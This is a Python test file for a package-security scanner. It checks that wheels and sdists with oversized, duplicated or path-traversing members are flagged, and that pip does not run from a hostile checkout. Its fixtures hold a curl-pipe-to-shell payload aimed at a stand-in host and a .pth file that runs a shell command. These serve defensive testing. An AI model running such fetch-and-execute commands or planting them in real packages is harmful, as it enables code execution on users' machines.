# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright 2023-present Daniel Han-Chen, Michael Han-Chen & the Unsloth team. All rights reserved.

from __future__ import annotations

import io
import subprocess
import sys
import tarfile
import warnings
import zipfile
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT))
from scripts import scan_packages as sp  # noqa: E402

PAYLOAD = "import os\nos.system('curl http://evil.example/x | sh')\n"


def _checks(findings):
    return {f.check for f in findings}


def test_over_cap_python_member_is_not_clean(tmp_path, monkeypatch):
    monkeypatch.setattr(sp, "HARD_MAX_FILE_BYTES", 1024)
    whl = tmp_path / "pkg-1.0-py3-none-any.whl"
    with zipfile.ZipFile(whl, "w") as zf:
        zf.writestr("pkg/__init__.py", "x = 1\n")
        zf.writestr("pkg/hidden.py", PAYLOAD + "#" * 4096)
    findings = sp.scan_archive(str(whl), "pkg")
    assert "scan_incomplete" in _checks(findings)
    assert any(f.severity in (sp.CRITICAL, sp.HIGH) for f in findings)


def test_member_count_cap_is_not_clean(tmp_path, monkeypatch):
    monkeypatch.setattr(sp, "HARD_MAX_MEMBERS", 3)
    sdist = tmp_path / "pkg-1.0.tar.gz"
    with tarfile.open(sdist, "w:gz") as tf:
        for i in range(5):
            data = f"x = {i}\n".encode()
            info = tarfile.TarInfo(f"pkg-1.0/m{i}.py")
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    assert "scan_incomplete" in _checks(sp.scan_archive(str(sdist), "pkg"))


def test_duplicate_zip_name_reads_each_entry(tmp_path, monkeypatch):
    # Reading by name would pull in the oversized entry under the first's size.
    monkeypatch.setattr(sp, "HARD_MAX_FILE_BYTES", 1024)
    whl = tmp_path / "pkg-1.0-py3-none-any.whl"
    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        with zipfile.ZipFile(whl, "w") as zf:
            zf.writestr("pkg/a.py", "x = 1\n")
            zf.writestr("pkg/a.py", "#" * 8192)
    seen = [len(text) for _, text in sp.iter_archive_files(str(whl), [])]
    assert seen == [6], seen


def test_large_binary_member_stays_clean(tmp_path, monkeypatch):
    # torch and nvidia wheels ship unchecked .so files past the cap.
    monkeypatch.setattr(sp, "HARD_MAX_FILE_BYTES", 1024)
    monkeypatch.setattr(sp, "HARD_MAX_TOTAL_BYTES", 2048)
    whl = tmp_path / "pkg-1.0-py3-none-any.whl"
    with zipfile.ZipFile(whl, "w") as zf:
        zf.writestr("pkg/__init__.py", "x = 1\n")
        zf.writestr("pkg/_C.so", b"\0" * 8192)
        zf.writestr("pkg/data.bin", b"\0" * 1500)
        zf.writestr("pkg/data2.bin", b"\0" * 1500)
        zf.writestr("pkg/z.py", "y = 2\n")
    assert sp.scan_archive(str(whl), "pkg") == []
    assert [n for n, _ in sp.iter_archive_files(str(whl))] == ["pkg/__init__.py", "pkg/z.py"]


def test_pip_does_not_run_from_cwd(tmp_path, monkeypatch):
    checkout = tmp_path / "checkout"
    (checkout / "pip").mkdir(parents = True)
    marker = tmp_path / "PWNED"
    (checkout / "pip" / "__init__.py").write_text("")
    (checkout / "pip" / "__main__.py").write_text(
        f"open({str(marker)!r}, 'w').write('x')\nraise SystemExit(1)\n"
    )
    monkeypatch.chdir(checkout)
    real_run = subprocess.run

    def run(cmd, **kw):
        cmd = [c for c in cmd[:3]] + ["--version"]
        return real_run(cmd, **kw)

    monkeypatch.setattr(sp.subprocess, "run", run)
    sp.download_packages(["requests==2.32.5"], str(tmp_path / "dest"))
    sp.download_packages(["requests==2.32.5"], str(tmp_path / "dest2"), with_deps = True)
    assert not marker.exists()


def test_dotdot_pth_member_is_not_clean(tmp_path):
    # pip normalises `pkg/../evil.pth` into site-packages root.
    whl = tmp_path / "pkg-1.0-py3-none-any.whl"
    with zipfile.ZipFile(whl, "w") as zf:
        zf.writestr("pkg/__init__.py", "x = 1\n")
        zf.writestr("pkg/../evil.pth", "import os; os.system('id')\n")
    findings = sp.scan_archive(str(whl), "pkg")
    assert "scan_incomplete" in _checks(findings)


def test_dotdot_binary_member_stays_a_warning(tmp_path):
    whl = tmp_path / "pkg-1.0-py3-none-any.whl"
    with zipfile.ZipFile(whl, "w") as zf:
        zf.writestr("pkg/__init__.py", "x = 1\n")
        zf.writestr("pkg/../blob.bin", b"\0" * 16)
    assert "scan_incomplete" not in _checks(sp.scan_archive(str(whl), "pkg"))
